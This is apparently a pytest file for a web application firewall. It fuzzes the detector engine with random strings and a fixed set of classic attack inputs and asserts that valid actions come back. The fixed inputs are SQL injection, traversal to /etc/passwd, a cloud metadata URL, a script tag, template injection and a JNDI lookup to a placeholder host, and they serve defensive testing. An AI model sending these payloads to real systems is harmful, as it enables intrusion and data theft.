import random
import string

from waf.core.detectors.engine import analyze_request_context, build_request_context


def _fuzz_cases(count: int = 80):
    rng = random.Random(20260816)
    alphabet = string.ascii_letters + string.digits + string.punctuation + " العربية你好\u200d\n\t"
    fixed = [
        "",
        "' OR 1=1 --",
        "../../../../etc/passwd",
        "http://169.254.169.254/latest/meta-data/",
        "Bearer " + ("A" * 512),
        "<script>alert(1)</script>",
        "{{7*7}} ${jndi:ldap://example.invalid/a}",
        "\x00\x01\x02\uffff",
    ]
    yield from fixed
    for _ in range(count):
        size = rng.choice([1, 4, 16, 64, 256, 1024, 4096])
        yield "".join(rng.choice(alphabet) for _ in range(size))


def test_all_detectors_survive_adversarial_fuzz_inputs():
    allowed_actions = {"ALLOW", "SUSPICIOUS", "BLOCK", "MONITOR"}

    for index, value in enumerate(_fuzz_cases()):
        parsed_request = {
            "method": "POST" if index % 2 else "GET",
            "path": "/fuzz/" + value[:80],
            "query": "q=" + value,
            "headers": {
                "content-type": "application/json",
                "user-agent": value[:160],
                "x-forwarded-for": "198.51.100.10",
            },
            "body": value.encode("utf-8", errors="replace"),
        }
        context = build_request_context(parsed_request, "198.51.100.10")
        summary = analyze_request_context(context)

        assert summary["action"] in allowed_actions
        assert isinstance(summary["findings"], list)
        assert isinstance(summary["detectors"], dict)
        for finding in summary["findings"]:
            assert finding["recommended_action"] in {"ALLOW", "SUSPICIOUS", "BLOCK"}
            assert finding.get("enforcement_action") in {"ALLOW", "SUSPICIOUS", "BLOCK", "MONITOR"}
            assert isinstance(finding.get("matched_evidence", []), list)
